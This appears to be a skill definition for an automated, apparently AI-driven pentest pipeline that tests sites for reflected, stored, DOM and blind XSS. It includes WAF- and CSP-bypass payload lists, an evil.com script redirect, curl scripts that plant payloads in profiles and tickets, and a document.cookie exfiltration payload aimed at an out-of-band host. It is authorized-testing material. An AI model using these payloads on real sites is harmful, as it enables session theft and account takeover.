---
skill_id: skill.family.xss
name: Cross-Site Scripting (XSS)
version: 1.1.0
category: vulnerability_testing
family_id: xss
phase_ids:
- P03
- P04
- P12
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- dalfox
optional_tools:
- nuclei-xss
- wapiti
- curl
- xss-verification-probe
fallback_tools:
- nuclei-xss
- wapiti
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.xss
- skill.stored_xss_testing
aliases:
- xss
- cross site scripting
- cross-site scripting
- stored xss
- reflected xss
- dom xss
- svg xss
- blind xss
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica xss (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Cross-Site Scripting (XSS) — Execução de script refletido/armazenado no contexto do navegador (callback/alert canário).

Família canônica `xss` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.xss`, `skill.stored_xss_testing`.

# When To Use

- Fase(s) primária(s): P12
- Fases relacionadas: P03, P04, P12
- Gatilhos/aliases: xss, cross site scripting, cross-site scripting, stored xss, reflected xss, dom xss, svg xss, blind xss

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `dalfox`

# Execution Strategy

1. contexto atributo: " autofocus onfocus=alert(document.domain)
2. blind/stored: payload com callback OOB (interactsh) — reflexão sem execução = candidate
3. verb tampering: payload sanitizado no POST pode passar no PUT/PATCH na mesma rota

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| dalfox | detecção com PoC de execução | stage 1 |
| xss-verification-probe | confirmação em browser real | stage 2 |

# Payload Candidates

- `"><svg/onload=alert(1)>`
- `'-alert(1)-'`
- `javascript:alert(1)`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: payload executado confirmado (alert/OOB callback)
- strong: request/response com reflexão não-escapada
- weak: reflexão HTML-encodada (&lt;script&gt;)
- weak: dalfox sem PoC de execução

Política de evidência: xss: reflexão encodada NÃO é XSS; sem execução = candidate

# Validation Logic

- **Sinal de confirmação**: Execução de script refletido/armazenado no contexto do navegador (callback/alert canário).
- **Método seguro**: Injetar payload inócuo (canário) e confirmar reflexão executável — sem roubo de sessão real.
- **Ferramentas de confirmação**: `dalfox`, `nuclei-xss`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.xss": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "xss"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.xss, skill.stored_xss_testing) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.xss — Cross-Site Scripting Testing

> Fonte: `skills/vulnerability_testing/xss.md` (superseded_by skill.family.xss)

### Objective

Identify Cross-Site Scripting (XSS) vulnerabilities — reflected, stored, and DOM-based — in web application parameters. Confirm XSS **execution** (not just reflection) with a non-destructive proof-of-concept payload (e.g., `alert(document.domain)` or OOB callback). Do NOT craft account-takeover or credential-harvesting payloads unless explicitly authorized for post-exploitation.

### When To Use

Select this skill when:
- `cross_phase_memory.parameters` contains reflected/output parameters from P04
- Active hypotheses include `xss_sqli_candidate_parameter` or `reflected_parameter_found`
- Phase P12 is the current `current_pentest_phase_id`
- Target renders user input in HTML (search results, error messages, profile fields, HTTP headers reflected in responses)
- Reports mention blind XSS, stored XSS in admin panels, or DOM-based sinks

### Preconditions

- HTTP parameters from P04 parameter discovery
- dalfox or equivalent available in Kali container
- Authorization includes injection testing
- For stored XSS: two accounts exist (attacker stores, victim views)

### Offensive Reasoning

XSS is client-side code execution. A pentester thinks:

- "Does this search parameter reflect my input directly in the HTML? Classic reflected XSS."
- "Can I store a payload in a profile/comment field that executes when an admin views it? Stored XSS for ATO."
- "Is there a `postMessage` handler or `location.hash` processing? DOM XSS without server reflection."
- "Does a CSP exist? Can I bypass it using JSONP endpoints or CDN sources?"
- "Is `HttpOnly` missing on session cookies? XSS → session hijack."
- "Is there an `X-XSS-Protection: 0` header that disables browser XSS filter?"
- "Does the app reflect User-Agent or Referer headers in the response? Header-based XSS."

Priority targets (from HackerOne TOPXSS patterns):
1. Search/query parameters (high reflection likelihood)
2. Error messages (URL parameter reflected in "page not found")
3. Profile/bio/comment fields (stored XSS → admin panel → ATO)
4. File upload names (reflected in success/error messages)
5. Redirect parameters that reflect the destination in the page
6. HTTP headers reflected in responses (User-Agent, Referer, X-Forwarded-For)
7. OAuth `state` and `redirect_uri` parameters

### Execution Strategy

1. **Reflected XSS scan** — run `dalfox url` on discovered GET/POST parameters from P04
2. **Header-based XSS check** — test User-Agent, Referer with `"><script>alert(1)</script>`
3. **Stored XSS check** — manually test comment/profile/bio/name fields with OOB payload if dalfox doesn't cover them
4. **DOM XSS analysis** — search JavaScript source for `innerHTML`, `document.write`, `eval`, `location.hash`, `document.URL`, `location.search` sinks
5. **CSP analysis** — check `Content-Security-Policy` header and identify bypass vectors (JSONP, unsafe-inline, wildcard CDN)
6. **Execution confirmation** — use `alert(document.domain)` (reflected, non-destructive) or interactsh URL (blind/stored) to confirm actual execution, not just reflection

**HOW to test each type:**

```bash
### Reflected XSS with dalfox
dalfox url "https://target.com/search?q=FUZZ" \
  --cookie "session=YOUR_SESSION" \
  --only-poc r \
  --output dalfox_results.json

### Manual reflected test — check if payload reaches HTML unescaped
curl -s "https://target.com/search?q=xsstest1337<script>alert(1)</script>" \
  | grep -i "xsstest1337"

### Header-based XSS test
curl -s "https://target.com/" \
  -H 'User-Agent: "><script>alert(1)</script>' \
  | grep -i "script"

### DOM XSS — check JS source for sinks
curl -s "https://target.com/app.js" | grep -E "innerHTML|document\.write|eval|location\.hash"

### CSP check
curl -sI "https://target.com/" | grep -i "content-security-policy"
```

Never use:
- `document.cookie` theft without explicit authorization
- `fetch()` to exfiltrate data
- Keyloggers or credential harvesters

### Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| dalfox | Fast XSS detection with parameter fuzzing | Always first |
| xsstrike | Advanced XSS with DOM analysis and WAF bypass | For DOM XSS or WAF-protected targets |
| wapiti | Web app scanner including XSS | Fallback/supplementary |
| ffuf | Manual XSS payload fuzzing | When tools fail or WAF evasion needed |

### Payload Candidates

**Detection payloads (non-destructive, use `alert(document.domain)` not `alert(1)`):**
```html
<!-- HTML context — basic -->
<script>alert(document.domain)</script>
"><script>alert(document.domain)</script>
'><script>alert(document.domain)</script>

<!-- Attribute context — event handler injection -->
" onmouseover="alert(document.domain)" x="
' onclick='alert(document.domain)
" autofocus onfocus="alert(document.domain)

<!-- JavaScript context — string escape -->
';alert(document.domain)//
\';alert(document.domain)//

<!-- URL context -->
javascript:alert(document.domain)

<!-- OOB confirmation for blind/stored (interactsh) -->
"><script>fetch('https://{{oob_host}}/x?d='+document.domain)</script>
"><img src=x onerror="fetch('https://{{oob_host}}/x?d='+document.domain)">
```

**WAF bypass techniques (from HackerOne reports):**
```html
<!-- HTML entity encoding -->
&#60;script&#62;alert(1)&#60;/script&#62;

<!-- Unicode normalization -->
＜script＞alert(1)＜/script＞

<!-- Mixed case (bypass case-sensitive filters) -->
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>

<!-- Tag attribute split -->
<scr ipt>alert(1)</scr ipt>
<script/src="data:,alert(1)">

<!-- Template literal (JS context) -->
${alert(document.domain)}

<!-- SVG-based (bypass HTML sanitizers) -->
<svg onload=alert(document.domain)>
<svg><script>alert(document.domain)</script></svg>

<!-- Polyglot -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert(document.domain) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert(document.domain)//>\x3e
```

**CSP bypass patterns:**
```
### If CSP allows 'unsafe-eval' → use eval()
### If CDN like *.cloudflare.com allowed → look for JSONP endpoint on that CDN
### If 'nonce' is predictable → predict it
### script-src 'self' + open redirect → /redirect?url=//evil.com/evil.js
```

**API-only XSS (no frontend, direct-to-backend):** some endpoints sanitize input
on the verb the frontend actually uses (usually `POST`) but not on siblings
(`PUT`/`PATCH`) that a UI never calls but the router still accepts — same root
cause as `api_security.md`'s HTTP verb tampering technique, just with an XSS
payload as the body instead of a privilege-escalation field. Re-send the exact
payload that got sanitized on `POST` via `PUT`/`PATCH`/`X-HTTP-Method-Override`
on the same entity endpoint before concluding "sanitized" from a single verb.

### MCP Execution Requirements

```json
{
  "mcp_request_id": "mcp_P12_dalfox",
  "phase_id": "P12",
  "skill_id": "skill.vuln.xss",
  "tool_name": "dalfox",
  "profile": "dalfox_xss",
  "target": "{{http_target_url_with_params}}",
  "arguments": {
    "output_format": "json",
    "only_poc": true,
    "skip_bav": false,
    "timeout": 30,
    "cookie": "{{session_cookie}}"
  },
  "expected_evidence": ["xss_payload_reflected", "injection_point", "proof_of_concept_url", "execution_confirmed"]
}
```

### Expected Evidence

| Evidence Type | Description | Required | HOW to collect |
|--------------|-------------|---------|----------------|
| `xss_payload_reflected` | The exact payload that triggered XSS | Yes | Dalfox PoC output or curl response showing payload in HTML |
| `injection_point` | URL + parameter name where XSS fires | Yes | Dalfox report or manual curl test |
| `proof_of_concept_url` | Full URL that demonstrates XSS | Yes | Dalfox `--only-poc` output |
| `execution_confirmed` | Browser/OOB confirmation of actual JS execution | Yes | Screenshot of alert() OR interactsh callback log |
| `xss_type` | reflected / stored / dom | Yes | From test methodology |
| `csp_header` | Content-Security-Policy header value | Recommended | `curl -sI URL \| grep -i csp` |
| `httponly_flag` | Whether session cookie has HttpOnly | Recommended | `curl -sI URL \| grep -i set-cookie` |
| `execution_context` | HTML / attribute / JavaScript / URL context | Recommended | Inferred from injection point |

**HOW to confirm execution (not just reflection):**
```bash
### Method 1: Browser screenshot showing alert(document.domain)
### Open the PoC URL in a real browser and take screenshot

### Method 2: OOB callback via interactsh (for blind/stored XSS)
### Generate interactsh host: interactsh-client -server https://interact.sh
### Use payload: "><script>fetch('https://YOURHOST.interact.sh/x?d='+document.domain)</script>
### Wait for DNS + HTTP callback in interactsh-client output

### Method 3: dalfox verification
dalfox url "https://target.com/search?q=FUZZ" --only-poc r --found-action "echo FOUND:"
```

### Headless Browser Execution (este ambiente) — `browser-xss`

DOM/client-side XSS **não é detectável por HTTP**: o payload é renderizado e
executado pelo Angular/SPA **no navegador**, e a prova/solve costuma ser emitida
client-side (ex.: WebSocket `socket.io`). Por isso, para validar XSS client-side
use a tool **`browser-xss`** (chromium headless no kali_runner), seguindo esta
disciplina aprendida em ambiente real:

> **Status de integração (corrigido em 2026-07-09)**: `run_browser_xss`
> (`exploit_browser_xss.py`) foi ligado por engano na fase P12 de todo scan
> `full` sem antes generalizá-lo — a implementação atual hardcoda a rota
> `/#/search?q=` e os 2 payloads exatos do desafio DOM XSS/Bonus Payload do
> **OWASP Juice Shop especificamente**. Rodar isso contra um alvo qualquer não
> é teste genérico de XSS, é replay de gabarito de um CTF conhecido — foi
> **revertido** do pipeline automático. Antes de religar: reescrever
> `run_browser_xss` para receber um candidato real descoberto por
> reconhecimento (ex.: `_effective_target` já upgradeado por
> `discovered_parameterized_urls` com um parâmetro `q=`/`search=` real, não a
> rota fixa) e testar o catálogo genérico de payloads deste arquivo — não só os
> 2 específicos do Juice Shop. Sem essa reescrita, `browser-xss` continua
> disponível só como ferramenta manual para laboratórios conhecidos, nunca
> como parte do teste automático de um alvo desconhecido.

1. **Rota correta**: navegue para a rota client-side que reflete o parâmetro no
   DOM (ex.: `/#/search?q=<payload>` em SPA), não o endpoint de API.
2. **`--headless=new`** (não o headless antigo) + `--no-sandbox --disable-gpu
   --disable-dev-shm-usage`.
3. **NUNCA use `--virtual-time-budget` nem `--dump-dom` para isto**: o
   virtual-time **quebra o timing do WebSocket/async**, e o dump sai antes do
   socket conectar/emitir. O XSS "executa" mas o sinal nunca chega → você perde
   o solve. Use **tempo REAL**.
4. **Mantenha o navegador vivo ~12–16s reais** (envolva com `timeout 16
   chromium ...`, rc 124 é esperado) para o socket.io conectar e o componente
   emitir o evento ao servidor / o callback OOB ser disparado.

#### Evidência (controle de falso-positivo — CRÍTICO)

> **"O navegador rodou" NÃO é evidência de execução.** Esse foi o erro: marcar
> `confirmed` só porque o chromium terminou (rc 0/124). Num alvo que NEM TEM a
> rota (ex.: DVWA `/#/search`), o navegador roda e nada acontece → falso-positivo.

Confirmação client-side exige **sinal out-of-band REAL**:
- **Callback OOB** (`interactsh`): payload `<iframe src="http://OOBHOST/xss-NONCE">`
  ou `<img src=x onerror="fetch('http://OOBHOST/NONCE')">` → confirmar pelo log
  do interactsh (NONCE recebido). **Este é o sinal genérico e portável.**
- **Solve server-side observável** (quando a app reporta, ex.: score-board) — fora
  do escopo da skill genérica; é verificação do orquestrador.
- **Marcador no DOM pós-execução** capturado via CDP (navigate→wait→evaluate).

Sem nenhum desses → status **`candidate`** (possibilidade), nunca `confirmed`.

### Validation Logic

**HOW to validate — step by step:**

1. **Check if input appears unescaped in response**: Search curl output for your unique canary string (`xsstest1337`) appearing literally (not HTML-encoded `&lt;script&gt;`).
2. **Confirm context**: Is the canary in HTML body, inside a `<script>` tag, in an attribute, or in a URL? Each context needs a different payload.
3. **Verify execution**: The payload must execute JavaScript, not just appear in the DOM. A reflected `<script>` tag that is HTML-encoded (`&lt;script&gt;`) is NOT XSS.
4. **Browser/OOB confirmation**: Open the PoC URL in a browser OR wait for interactsh OOB callback. This is the definitive execution proof.

Status decisions:
- `validated`: Payload executes JS in browser (alert fires) OR OOB callback received for blind XSS. Dalfox marks it as confirmed PoC.
- `partial`: Input reflected unescaped in HTML but no execution confirmed (browser blocks, sandbox prevents, no OOB received yet).
- `inconclusive`: All inputs HTML-encoded or sanitized; dalfox found no PoC.
- `blocked`: WAF blocks all attempts; dalfox returns all 403/WAF responses.

**FALSE POSITIVE check**: HTML-encoded reflection (`&lt;script&gt;`) is NOT XSS. `<` must appear as literal `<` in the rendered DOM to be exploitable. Dalfox validates execution, not just reflection — trust its PoC output only when it confirms actual JS execution.

### Retry Strategy

Attempt 1: `dalfox` with default payloads and session cookie

Attempt 2 (WAF blocking):
- Use encoded payloads: HTML entities (`&#60;`), Unicode (`＜`), mixed-case
- Try `dalfox --skip-grepping` to avoid WAF trigger patterns
- Try `xsstrike` with `--fuzzer` for WAF-aware bypass
- Switch to `wapiti` for passive-style detection
- For DOM XSS: use `xsstrike --dom` to analyze sink-source chains
- Log: "dalfox_waf_blocked, encoding_changed, fallback=xsstrike"

#### reddelexc Techniques (2.1.0)

##### SVG-Based XSS Delivery (high bounty vector — GitLab $16k, $13.9k)
SVG files are parsed as XML, allowing embedded `<script>` tags to execute in the browser.
```
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```
Upload as avatar/attachment. Confirm serving domain matches target (same-origin) for full impact.

##### Web Cache Poisoning → Stored XSS
1. Inject XSS payload via unkeyed header (X-Forwarded-Host, X-Original-URL).
2. If response is cached, ALL users receive the poisoned response.
3. Signals: `Cache-Control: public`, `Age:` header, CDN layer (Cloudflare, Akamai, Fastly).
4. PayPal cache poisoning → XSS bounty: $18,900.

##### Prototype Pollution → DOM XSS
1. Pollute `Object.prototype` via URL fragment: `?__proto__[innerHTML]=<img onerror=alert(1) src=x>`
2. If the app iterates URL params and assigns to object properties without sanitization → pollution.
3. Signals: JS framework merging user params into config objects (lodash merge, jQuery extend).

##### Blind XSS in Admin/Internal Tools
Admin panel XSS can fire days later when a support agent reviews the submission.
- Use a payload that calls back to your interactsh endpoint.
- Capture admin cookie, page URL, and browser UA from the OOB hit.

#### codebygk Techniques (3.0.0)

##### Diagram Library Stored XSS (GitLab — $16,000 / $13,950)
Markdown renderers using Mermaid, Kroki, or similar diagram libraries may execute JS:
```bash
### Test Mermaid injection in any markdown field (issue description, wiki, comment)
### Payload in diagram syntax that breaks out of the rendering context
curl -s -X POST "https://target.com/api/projects/1/issues" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"title":"test","description":"```mermaid\nflowchart LR\nA-->\"<img src=x onerror=alert(1)>\"\n```"}'
### Check if diagram is rendered as HTML without sanitization
### GitLab DesignReferenceFilter was affected: Gollum wiki macros too
```

##### CSP Bypass via Stored XSS (GitLab Notes — $13,950)
When CSP is present, look for JSONP callbacks and trusted script-src domains:
```bash
### Check CSP header for trusted domains with JSONP endpoints
curl -sI "https://target.com/" | grep -i "content-security-policy"
### If CSP allows *.googleapis.com or *.gstatic.com → look for JSONP callbacks
### Payload: <script src="https://trusted-domain.com/callback?cb=alert(1)"></script>
### In GitLab: Notes field accepted stored XSS that bypassed inline script CSP
### via trusted script-src domain with open JSONP endpoint
```

### Chaining Opportunities

| Signal | Creates Hypothesis | Feeds Skill |
|--------|-------------------|------------|
| Stored XSS in admin-visible field | `stored_xss_admin_context_ato` | `vulnerability_testing/auth_bypass.md` |
| No `HttpOnly` on session cookie | `session_hijack_via_xss` | `vulnerability_testing/auth_bypass.md` |
| CSP bypass via JSONP | `csp_bypass_candidate` | (manual exploitation phase) |
| DOM XSS via `postMessage` | `dom_xss_cross_origin` | (manual exploitation phase) |
| XSS on login page | `phishing_via_xss_login` | `attack_chains/exposed_git_to_credential_leak.md` |
| XSS + no CSRF token | `xss_csrf_combo` | `vulnerability_testing/csrf.md` |
| Reflected XSS in OAuth flow | `oauth_xss_token_steal` | `vulnerability_testing/jwt_oauth.md` |

### Post-Execution Updates

```json
{
  "vulnerabilidades_encontradas": ["<XSS finding with payload, endpoint, type, severity>"],
  "cross_phase_memory.xss_findings": ["<injectable URL+param pairs>"],
  "active_hypotheses": ["<per chaining signal>"],
  "attack_paths": ["<if stored XSS in admin context found>"],
  "phase_ledger.P12.status": "completed|partial|blocked",
  "phase_ledger.P12.evidence_ids": ["<evidence_id>"],
  "pentest_phase_index": 12
}
```

#### Changelog

##### 3.1.0
- Source: validação em ambiente real (OWASP JuiceShop + DVWA)
- Change type: technique_enrichment + false_positive_control
- Added: tool `browser-xss` (chromium headless) e seção "Headless Browser Execution (este ambiente)" — disciplina de execução: rota client-side, `--headless=new`, PROIBIDO `--virtual-time-budget`/`--dump-dom` (quebram WebSocket/timing), manter vivo ~12-16s reais p/ socket.io emitir.
- Added (FP control): "navegador rodou" NÃO é evidência — confirmação client-side exige sinal OOB real (interactsh callback / solve server-side / marcador DOM via CDP); senão `candidate`. (Lição: browser_xss marcava `confirmed` por rc 0/124, gerando FP no DVWA.)
- Approved by: pending_human_review
- Approved at: 2026-06-08T00:00:00Z

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Diagram library stored XSS (Mermaid/Kroki, $16k GitLab), CSP bypass via JSONP on trusted domains ($13.9k GitLab Notes).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: SVG file delivery, web cache poisoning → XSS, prototype pollution DOM XSS, blind XSS admin context from reddelexc TOPXSS.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: WAF bypass payload catalog, DOM XSS sink identification, header-based XSS, OAuth parameter XSS, execution confirmation (OOB + browser), CSP bypass patterns, HOW-TO for each validation step.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

### skill.stored_xss_testing — Stored XSS Testing

> Fonte: `skills/vulnerability_testing/stored_xss_testing.md` (superseded_by skill.family.xss)

### Objective

Validate stored (persistent) XSS by injecting benign marker payloads into data-persistence endpoints and confirming execution in rendering contexts. Two-step process: (1) submit via POST/PUT, (2) retrieve and confirm the payload survived without HTML encoding and appears in an executable context. Blind stored XSS uses OOB callbacks (authorized only) to confirm execution in contexts not directly visible to the tester.

### When To Use

Use when user-controlled input is persisted and later rendered in HTML:
- Profile fields: name, bio, address, company, job title
- Comments, reviews, forum posts, ticket descriptions
- File upload filenames rendered in UI
- Email templates / notification content
- Admin panels that render user-submitted data
- Webhook URL fields or callback URLs displayed in admin views
- Error message customization fields
- Any `PATCH /api/user` or `PUT /api/profile` endpoint that stores text fields

### Preconditions

- The form or API endpoint is authorized for testing.
- Payloads are benign (unique string markers, not harmful scripts).
- Two accounts available: submitter (attacker perspective) and viewer (victim perspective).
- No real victim accounts targeted — only test accounts.

### Offensive Reasoning

- O que essa descoberta pode permitir? Session theft, account action abuse, credential phishing in victim's browser.
- Isso pode gerar pivo? Yes, stored XSS in admin panel = every admin that views the data is affected.
- Isso pode expor credenciais? Stored XSS can exfiltrate cookies/tokens from victim's browser.
- Isso pode aumentar superficie? Yes, it identifies stored rendering contexts missed by reflected XSS tests.
- Isso pode virar attack path? Yes, stored XSS in admin panel = one submission → all admin session tokens.

Common HackerOne patterns:
- **Profile name XSS**: `<script>alert(1)</script>` in name field → rendered when other users view profile.
- **Comment/review XSS**: Markdown or rich-text field allows raw HTML → stored in DB → rendered to all viewers.
- **File upload filename**: `"><img src=x onerror=alert(1)>.jpg` → rendered as link in admin file list.
- **Email field in admin panel**: Admin dashboard table renders user's email without encoding → stored XSS via email registration.
- **Support ticket**: User-submitted ticket body rendered in admin support view → blind stored XSS.
- **Webhook URL field**: `javascript:alert(1)` in URL field rendered as `<a href="...">` → XSS on click.

### Execution Strategy

**HOW to submit the stored XSS payload:**
```bash
### Step 1: Submit benign unique marker via POST/PUT
### Use a unique, recognizable marker — NOT alert(1), which WAFs block and doesn't prove execution
### Format: XSSMARKER_<unique_id> embedded in a tag that would execute if unescaped
MARKER="STOREDXSS1337"

### HTML context payload (most common):
curl -s -X PUT "https://target.com/api/user/profile" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"bio\": \"<script>window.STOREDXSS=1;/*${MARKER}*/</script>\"}" \
  -w "\nSTATUS: %{http_code}\n"

### img onerror (often bypasses CSP better):
curl -s -X PUT "https://target.com/api/user/profile" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"bio\": \"<img src=x onerror=\\\"window.${MARKER}=1\\\">\"}" \
  -w "\nSTATUS: %{http_code}\n"

### Attribute injection (when input is placed inside HTML attribute):
### Test this variant if the above is filtered
curl -s -X PUT "https://target.com/api/user/profile" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"website\": \"javascript:window.${MARKER}=1\"}" \
  -w "\nSTATUS: %{http_code}\n"
```

**HOW to retrieve and check if the payload survived:**
```bash
### Step 2: Retrieve the page where the stored data appears
### Use a different account (viewer perspective)
curl -s "https://target.com/users/SUBMITTER_USER_ID" \
  -H "Authorization: Bearer VIEWER_TOKEN" \
  | grep -o "${MARKER}"
### If marker appears AND it's NOT HTML-encoded: payload survived storage

### Check if the payload is encoded or raw:
curl -s "https://target.com/users/SUBMITTER_USER_ID" \
  -H "Authorization: Bearer VIEWER_TOKEN" \
  | grep -oE "&lt;.*&gt;|<[^>]+>"
### &lt;script&gt; = HTML-encoded = NOT executable (safe)
### <script> = raw HTML tag = EXECUTABLE (stored XSS confirmed)

### For API responses (JSON rendered client-side):
curl -s "https://target.com/api/users/SUBMITTER_USER_ID" \
  -H "Authorization: Bearer VIEWER_TOKEN" \
  | python3 -m json.tool | grep -i "bio\|name\|description"
### Raw <script> in JSON response: rendered client-side = stored XSS in SPA
```

**HOW to test across different rendering contexts:**
```bash
### Test multiple storage fields — each may use different HTML encoding
FIELDS='["name", "bio", "company", "website", "location", "job_title"]'

for field in name bio company website location job_title; do
  # Submit marker
  curl -s -X PATCH "https://target.com/api/profile" \
    -H "Authorization: Bearer SUBMITTER_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"$field\": \"<img src=x onerror=window.XSS_${field}=1>\"}" \
    -o /dev/null -w "Submit $field: %{http_code}\n"
  
  # Retrieve and check
  curl -s "https://target.com/profile/SUBMITTER_ID" \
    -H "Authorization: Bearer VIEWER_TOKEN" \
    | grep -c "onerror" | xargs echo "$field rendered raw onerror count:"
done
```

**HOW to test blind stored XSS (OOB — authorized only):**
```bash
### For admin panels, support queues, or email contexts where you can't directly view the rendering
OOB_HOST="YOUR_HOST.oast.me"  # From interactsh

### Submit OOB XSS payload that fires when an admin views the ticket/profile
curl -s -X POST "https://target.com/api/support/ticket" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{
    \"title\": \"Test ticket\",
    \"body\": \"<img src=https://${OOB_HOST}/admin_rendered?field=body>\"
  }" \
  -w "\nSTATUS: %{http_code}\n"

### Wait for admin to view the ticket (or trigger yourself if you have admin access)
### Monitor interactsh: HTTP request from target server's IP = stored XSS fires in admin browser

### For richer confirmation (requires authorized OOB):
### "<script>fetch('https://${OOB_HOST}/'+document.cookie)</script>"
### IMPORTANT: Only send this when OOB exfiltration is explicitly authorized — this is blind confirmation
```

**HOW to test file upload filename XSS:**
```bash
### Create a file with a malicious name
FILENAME='"><img src=x onerror=window.XSS_FILENAME=1>.jpg'

### Upload the file
curl -s -X POST "https://target.com/api/upload" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -F "file=@/tmp/test.jpg;filename=${FILENAME}" \
  -w "\nSTATUS: %{http_code}\n"

### Retrieve the file list page to check rendering
curl -s "https://target.com/files" \
  -H "Authorization: Bearer VIEWER_TOKEN" \
  | grep -i "onerror\|XSS_FILENAME"
```

**Negative control — confirm encoding when properly sanitized:**
```bash
### Submit the same payload to a field that SHOULD be properly encoded
curl -s -X PUT "https://target.com/api/user/profile" \
  -H "Authorization: Bearer SUBMITTER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bio": "Normal text <TESTMARKER>"}' \
  -w "\nSTATUS: %{http_code}\n"

curl -s "https://target.com/profile/SUBMITTER_ID" \
  -H "Authorization: Bearer VIEWER_TOKEN" \
  | grep "TESTMARKER"
### Should appear as &lt;TESTMARKER&gt; (encoded) — NOT as <TESTMARKER> (raw)
### If raw: encoding is completely absent for this field
```

### Tool Mapping

- curl: submit and retrieve controlled payloads.
- interactsh: OOB callback for blind stored XSS confirmation (authorized only).
- manual_http_probe: fallback for authenticated browser-only flows.

### Payload Candidates

HTML context (tag injection):
```html
<script>window.MARKER=1</script>
<img src=x onerror=window.MARKER=1>
<svg onload=window.MARKER=1>
<body onload=window.MARKER=1>
```

Attribute context (break out of attribute):
```html
"><img src=x onerror=window.MARKER=1>
'><img src=x onerror=window.MARKER=1>
```

JavaScript string context:
```javascript
\';window.MARKER=1;//
";window.MARKER=1;//
```

URL context:
```
javascript:window.MARKER=1
data:text/html,<script>window.MARKER=1</script>
```

OOB blind XSS (authorized only):
```html
<img src=https://OOB_HOST/FIELD_NAME>
<script src=https://OOB_HOST/FIELD_NAME.js></script>
```

### MCP Execution Requirements

Execute through MCP only. Missing MCP marks the phase blocked or partial.

### Expected Evidence

- `submission_request`: the PUT/POST request used to store the payload — exact payload string.
- `submission_response`: status code (201/200 = stored successfully).
- `retrieval_request`: the GET request used to fetch the rendered page.
- `retrieval_response_snippet`: the relevant HTML section showing the payload — raw `<script>` or `<img onerror>` = unescaped = XSS.
- `encoding_check`: does the retrieved response show `&lt;script&gt;` (encoded/safe) or `<script>` (raw/vulnerable)?
- `rendering_context`: HTML body / HTML attribute / JavaScript string / URL context — affects payload choice.
- `viewer_account_used`: confirm viewer was a different account from submitter.
- `negative_control`: same marker in a properly-encoded field — confirms encoding exists elsewhere.

**HOW to confirm stored XSS (not just HTML injection):**
- Payload appears in rendered HTML as raw (unescaped) tag: `<script>`, `<img onerror=`, `<svg onload=`
- Payload is in an executable context (not inside a `<!-- comment -->`, `<textarea>`, or CSS block where it wouldn't execute)
- Persistence confirmed: retrieve the page after clearing browser cache (or use a second fresh request) — payload still present

**HOW to distinguish severity:**
- **Critical**: Stored in admin panel view → all admins affected; stored XSS with session cookie access (`document.cookie`)
- **High**: Stored in user-visible shared content (comments, reviews) visible to all authenticated users
- **Medium**: Stored in own-profile view only (self-XSS — needs social engineering to exploit)
- **Low**: HTML injection that renders but doesn't execute (e.g., raw `<b>bold</b>` in an otherwise XSS-safe context)

### Validation Logic

**HOW to validate — step by step:**

1. **Submit payload**: POST/PUT the XSS marker to the storage endpoint — confirm 200/201.
2. **Retrieve as different user**: GET the rendering page with viewer account token.
3. **Check encoding**: does the HTML response contain raw `<tag>` or encoded `&lt;tag&gt;`?
4. **Confirm execution context**: is the raw tag inside an executable HTML context (not a textarea, pre, or HTML comment)?
5. **Check persistence**: send the GET request twice to confirm it's stored (not reflected).
6. **Run negative control**: same payload in a properly-encoded field should show `&lt;`.

Status decisions:
- `validated`: Payload appears unescaped in rendering context AND is in an executable HTML position (body, attribute, script). Two-retrieval persistence confirmed.
- `partial`: Payload appears unescaped but in a non-executable context (textarea, pre, HTML comment); OR payload stored but displayed in text-only context (no rendering).
